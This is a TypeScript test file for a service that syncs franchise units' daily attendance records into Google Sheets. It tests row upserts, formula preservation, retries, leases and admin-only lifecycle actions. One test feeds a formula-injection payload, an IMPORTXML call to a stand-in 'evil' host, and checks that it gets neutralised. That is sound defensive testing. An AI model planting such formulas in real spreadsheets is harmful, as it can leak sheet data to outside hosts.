import { describe, expect, it } from 'vitest';
import {
  syncMovementToGoogleSheet,
  verifyGoogleSheetAccess,
} from '@/src/services/integrations/googleSheetsApiClient';
import {
  retryPendingSyncs,
  syncSentMovementToSheets,
  type SyncDeps,
} from '@/src/services/integrations/integrationSyncService';
import {
  runIntegrationLifecycleAction,
  saveIntegrationForAdmin,
  validateFieldMapping,
} from '@/src/services/integrations/firestoreIntegrationService';
import type { SheetIntegrationConfig } from '@/src/types/integrations';
import type { MovementRecord } from '@/src/types/movements';
import { FakeFirestore } from './helpers/fakeFirestore';
import { FakeSheet } from './helpers/fakeSheets';
import { adminSession, UNIT_A } from './helpers/sessions';

function integration(over: Partial<SheetIntegrationConfig> = {}): SheetIntegrationConfig {
  return {
    integration_id: 'int-uni-a-1',
    unidade_id: 'UNI-A',
    unidade_nome: 'Unidade A',
    spreadsheet_url: 'https://docs.google.com/spreadsheets/d/abcdefghijklmnop/edit',
    spreadsheet_id: 'abcdefghijklmnop',
    sheet_name: 'Movimento Diário',
    integration_type: 'movimentos_diarios',
    field_mapping: {
      movimento_id: { field_key: 'movimento_id', column_letter: 'A', preserve_formula: true },
      data: { field_key: 'data', column_letter: 'B', preserve_formula: true },
      sessoes_25_min: { field_key: 'sessoes_25_min', column_letter: 'C', preserve_formula: true },
      total_atendimentos: { field_key: 'total_atendimentos', column_letter: 'D', preserve_formula: true },
      observacoes: { field_key: 'observacoes', column_letter: 'E', preserve_formula: false },
    },
    preserve_unmapped_columns: true,
    integration_status: 'ativa',
    active_since: '2026-01-01T00:00:00.000Z',
    created_at: '2026-01-01T00:00:00.000Z',
    updated_at: '2026-01-01T00:00:00.000Z',
    ...over,
  };
}

function movement(id = 'MOV-UNI-A-20261210-M-AAAA0001', over: Partial<MovementRecord> = {}): MovementRecord {
  return {
    movement_id: id,
    unidade_id: 'UNI-A',
    unidade_nome: 'Unidade A',
    data_movimento: '2026-12-10',
    periodo: 'Matutino',
    sessoes_25: 4,
    sessoes_50: 3,
    sessoes_experimentais: 2,
    faltas_experimentais: 1,
    faltas_clientes: 0,
    cancelamentos: 0,
    observacoes: 'tudo certo',
    total_atendimentos: 9,
    no_show_percentual: 33.3,
    status: 'Enviado',
    responsavel_uid: 'franq-a',
    responsavel_email: 'f@x',
    enviado_at: '2026-12-10T12:00:00.000Z',
    revisao: 2,
    created_at: '2026-12-10T11:00:00.000Z',
    updated_at: '2026-12-10T12:00:00.000Z',
    ...over,
  };
}

describe('Google Sheets — escrita por movement_id (planilha simulada)', () => {
  it('insere nova linha abaixo do cabeçalho e preserva colunas não mapeadas', async () => {
    const sheet = new FakeSheet();
    sheet.set('A1', 'ID');
    sheet.set('F1', 'Fórmula livre');
    sheet.set('F2', '=C2*2');
    const res = await syncMovementToGoogleSheet(integration(), movement(), sheet.client());
    expect(res.status).toBe('success');
    expect(res.operation).toBe('insert');
    expect(res.row_number).toBe(2);
    expect(sheet.cells.get('A2')).toBe('MOV-UNI-A-20261210-M-AAAA0001');
    expect(sheet.cells.get('B2')).toBe('2026-12-10');
    expect(sheet.cells.get('C2')).toBe(4);
    expect(sheet.cells.get('F2')).toBe('=C2*2'); // coluna não mapeada intacta
    expect(sheet.cells.get('A1')).toBe('ID'); // cabeçalho intacto
  });

  it('reenvio do mesmo movimento atualiza a mesma linha (sem duplicar)', async () => {
    const sheet = new FakeSheet();
    sheet.set('A1', 'ID');
    await syncMovementToGoogleSheet(integration(), movement(), sheet.client());
    const again = await syncMovementToGoogleSheet(integration(), movement(), sheet.client());
    expect(again.operation).toBe('update');
    expect(sheet.rowsWithValue('A', 'MOV-UNI-A-20261210-M-AAAA0001')).toEqual([2]);
  });

  it('movimentos diferentes ocupam linhas diferentes', async () => {
    const sheet = new FakeSheet();
    sheet.set('A1', 'ID');
    await syncMovementToGoogleSheet(integration(), movement('MOV-1'), sheet.client());
    await syncMovementToGoogleSheet(integration(), movement('MOV-2'), sheet.client());
    expect(sheet.rowsWithValue('A', 'MOV-1')).toEqual([2]);
    expect(sheet.rowsWithValue('A', 'MOV-2')).toEqual([3]);
  });

  it('preserva fórmula existente em coluna mapeada com preserve_formula', async () => {
    const sheet = new FakeSheet();
    sheet.set('A1', 'ID');
    sheet.set('A2', 'MOV-1');
    sheet.set('D2', '=SUM(C2:C2)');
    await syncMovementToGoogleSheet(integration(), movement('MOV-1'), sheet.client());
    expect(sheet.cells.get('D2')).toBe('=SUM(C2:C2)');
    expect(sheet.cells.get('C2')).toBe(4);
  });

  it('neutraliza injeção de fórmula em observações', async () => {
    const sheet = new FakeSheet();
    await syncMovementToGoogleSheet(
      integration(),
      movement('MOV-X', { observacoes: '=IMPORTXML("http://evil","//a")' }),
      sheet.client()
    );
    expect(String(sheet.cells.get('E2'))).toBe('\'=IMPORTXML("http://evil","//a")');
  });

  it('exige mapeamento da coluna movement_id', async () => {
    const i = integration();
    delete i.field_mapping.movimento_id;
    const res = await syncMovementToGoogleSheet(i, movement(), new FakeSheet().client());
    expect(res.status).toBe('error');
  });

  it('não sincroniza integração inativa e reporta erro de permissão do Google', async () => {
    const inactive = await syncMovementToGoogleSheet(integration({ integration_status: 'desativada' }), movement(), new FakeSheet().client());
    expect(inactive.status).toBe('skipped_inactive');
    const sheet = new FakeSheet();
    sheet.failWith = { status: 403, message: 'The caller does not have permission' };
    const denied = await syncMovementToGoogleSheet(integration(), movement(), sheet.client());
    expect(denied.status).toBe('error');
    expect(denied.error_message).toMatch(/editora/);
  });

  it('teste de conexão com escrita não destrutiva', async () => {
    const sheet = new FakeSheet();
    sheet.set('A1', '=CONCAT("I","D")');
    const ok = await verifyGoogleSheetAccess('abc', 'Movimento Diário', { writeTestColumn: 'A', client: sheet.client() });
    expect(ok.ok).toBe(true);
    expect(ok.write_test).toBe('ok');
    expect(sheet.cells.get('A1')).toBe('=CONCAT("I","D")');
    const missingTab = await verifyGoogleSheetAccess('abc', 'Outra', { client: sheet.client() });
    expect(missingTab.ok).toBe(false);
    const notConfigured = await verifyGoogleSheetAccess('abc', 'Movimento Diário', { client: null });
    expect(notConfigured.configured).toBe(false);
  });
});

describe('Sincronização com identidade de serviço (simulada)', () => {
  function setup() {
    const db = new FakeFirestore();
    const sheet = new FakeSheet();
    sheet.set('A1', 'ID');
    db.seed('integrations/int-uni-a-1', integration() as unknown as Record<string, unknown>);
    const deps: SyncDeps = {
      db,
      getToken: async () => 'service-token',
      isOAuthConfigured: async () => true,
      isServiceConfigured: () => true,
      sheetsClient: async () => sheet.client(),
    };
    return { db, sheet, deps };
  }

  it('envio de franqueado sincroniza, grava estado e log', async () => {
    const { db, sheet, deps } = setup();
    const summary = await syncSentMovementToSheets(movement(), deps);
    expect(summary).toMatchObject({ triggered: true, synced_count: 1, failed_count: 0 });
    expect(db.get('integration_sync_state/int-uni-a-1__MOV-UNI-A-20261210-M-AAAA0001')).toMatchObject({ status: 'success', row_number: 2 });
    expect(db.docsIn('integration_sync_logs')).toHaveLength(1);
    expect(db.get('integrations/int-uni-a-1')).toMatchObject({ last_sync_status: 'success', last_error: null });
    expect(sheet.rowsWithValue('A', 'MOV-UNI-A-20261210-M-AAAA0001')).toEqual([2]);
  });

  it('segundo disparo do mesmo movimento não escreve de novo (idempotente)', async () => {
    const { sheet, deps } = setup();
    await syncSentMovementToSheets(movement(), deps);
    const callsBefore = sheet.calls.length;
    const again = await syncSentMovementToSheets(movement(), deps);
    expect(again.synced_count).toBe(1);
    expect(sheet.calls.length).toBe(callsBefore);
  });

  it('falha fica registrada e o reenvio conclui depois', async () => {
    const { db, sheet, deps } = setup();
    db.seed('movements/MOV-UNI-A-20261210-M-AAAA0001', movement() as unknown as Record<string, unknown>);
    sheet.failWith = { status: 500, message: 'backendError' };
    const first = await syncSentMovementToSheets(movement(), deps);
    expect(first.failed_count).toBe(1);
    expect(db.get('integration_sync_state/int-uni-a-1__MOV-UNI-A-20261210-M-AAAA0001')).toMatchObject({ status: 'error', attempts: 1 });
    sheet.failWith = null;
    const report = await retryPendingSyncs({ trigger: 'reenvio_automatico' }, deps);
    expect(report).toMatchObject({ synced: 1, failed: 0 });
    expect(db.get('integration_sync_state/int-uni-a-1__MOV-UNI-A-20261210-M-AAAA0001')).toMatchObject({ status: 'success', attempts: 2 });
    expect(db.docsIn('integration_sync_logs')).toHaveLength(2);
  });

  it('reenvio ignora movimentos anteriores à ativação, rascunhos e unidades não autorizadas', async () => {
    const { db, deps } = setup();
    db.seed('movements/OLD', movement('OLD', { enviado_at: '2025-12-01T00:00:00.000Z' }) as unknown as Record<string, unknown>);
    db.seed('movements/DRAFT', movement('DRAFT', { status: 'Rascunho' }) as unknown as Record<string, unknown>);
    db.seed('movements/NEW', movement('NEW') as unknown as Record<string, unknown>);
    const restricted = await retryPendingSyncs({ unitIds: ['UNI-B'] }, deps);
    expect(restricted.synced).toBe(0);
    const report = await retryPendingSyncs({}, deps);
    expect(report.synced).toBe(1);
    expect(db.get('integration_sync_state/int-uni-a-1__NEW')).toBeDefined();
    expect(db.get('integration_sync_state/int-uni-a-1__OLD')).toBeUndefined();
  });

  it('lease em andamento impede gravação simultânea do mesmo movimento', async () => {
    const { db, sheet, deps } = setup();
    db.seed('integration_sync_state/int-uni-a-1__MOV-UNI-A-20261210-M-AAAA0001', {
      status: 'in_progress',
      attempts: 1,
      lease_until: new Date(Date.now() + 60000).toISOString(),
    });
    await syncSentMovementToSheets(movement(), deps);
    expect(sheet.calls.length).toBe(0);
  });

  it('sem identidade de serviço ou OAuth: informa pendência sem falhar', async () => {
    const { deps } = setup();
    const s1 = await syncSentMovementToSheets(movement(), { ...deps, isServiceConfigured: () => false });
    expect(s1.triggered).toBe(false);
    const s2 = await syncSentMovementToSheets(movement(), { ...deps, isOAuthConfigured: async () => false });
    expect(s2.triggered).toBe(false);
  });
});

describe('Configuração de integrações (admin)', () => {
  it('valida mapeamento: movement_id obrigatório, colunas únicas, campos conhecidos', () => {
    expect(() => validateFieldMapping({ data: { field_key: 'data', column_letter: 'B', preserve_formula: true } }, 'movimentos_diarios')).toThrow(/Identificador/);
    expect(() =>
      validateFieldMapping(
        {
          movimento_id: { field_key: 'movimento_id', column_letter: 'A', preserve_formula: true },
          data: { field_key: 'data', column_letter: 'a', preserve_formula: true },
        },
        'movimentos_diarios'
      )
    ).toThrow(/coluna A/);
    expect(() =>
      validateFieldMapping({ hack: { field_key: 'data', column_letter: 'Z', preserve_formula: true } } as never, 'movimentos_diarios')
    ).toThrow(/desconhecido/);
  });

  it('salvar integração não ativa sozinha e não permite trocar de unidade', async () => {
    const db = new FakeFirestore();
    const saved = await saveIntegrationForAdmin(
      {
        unidade_id: 'UNI-A',
        spreadsheet_url: 'https://docs.google.com/spreadsheets/d/abcdefghijklmnop/edit',
        sheet_name: 'Movimento Diário',
        integration_type: 'movimentos_diarios',
        field_mapping: integration().field_mapping,
        preserve_unmapped_columns: true,
      },
      adminSession(),
      'tok',
      db,
      async () => true
    );
    expect(saved.integration_status).toBe('aguardando_validacao');
    await expect(
      saveIntegrationForAdmin(
        { ...saved, unidade_id: 'UNI-B', integration_id: saved.integration_id, field_mapping: saved.field_mapping },
        adminSession(),
        'tok',
        db,
        async () => true
      )
    ).rejects.toMatchObject({ code: 'UNIT_CHANGE_NOT_ALLOWED' });
  });

  it('"Testar conexão" não ativa; "Ativar" ativa e define active_since; franqueado é recusado', async () => {
    const db = new FakeFirestore();
    db.seed('integrations/int-uni-a-1', integration({ integration_status: 'aguardando_validacao', active_since: null }) as unknown as Record<string, unknown>);
    const okCheck = async () => ({ configured: true, ok: true, status: 'ativa' as const, message: 'ok', write_test: 'ok' as const });
    const tested = await runIntegrationLifecycleAction('int-uni-a-1', 'test', adminSession(), 'tok', db, okCheck);
    expect(tested.integration.integration_status).toBe('aguardando_validacao');
    const activated = await runIntegrationLifecycleAction('int-uni-a-1', 'activate', adminSession(), 'tok', db, okCheck, () => true);
    expect(activated.integration.integration_status).toBe('ativa');
    expect(activated.integration.active_since).toBeTruthy();
    const failCheck = async () => ({ configured: true, ok: false, status: 'erro_de_conexao' as const, message: 'sem acesso' });
    const testedFail = await runIntegrationLifecycleAction('int-uni-a-1', 'test', adminSession(), 'tok', db, failCheck);
    expect(testedFail.integration.integration_status).toBe('ativa'); // teste manual não derruba integração ativa
    expect(testedFail.integration.last_error).toBe('sem acesso');
    const franq = { ...adminSession([UNIT_A]), user: { ...adminSession().user, role: 'franqueado' as const } };
    await expect(runIntegrationLifecycleAction('int-uni-a-1', 'deactivate', franq, 'tok', db, okCheck)).rejects.toMatchObject({ code: 'ADMIN_REQUIRED' });
  });
});
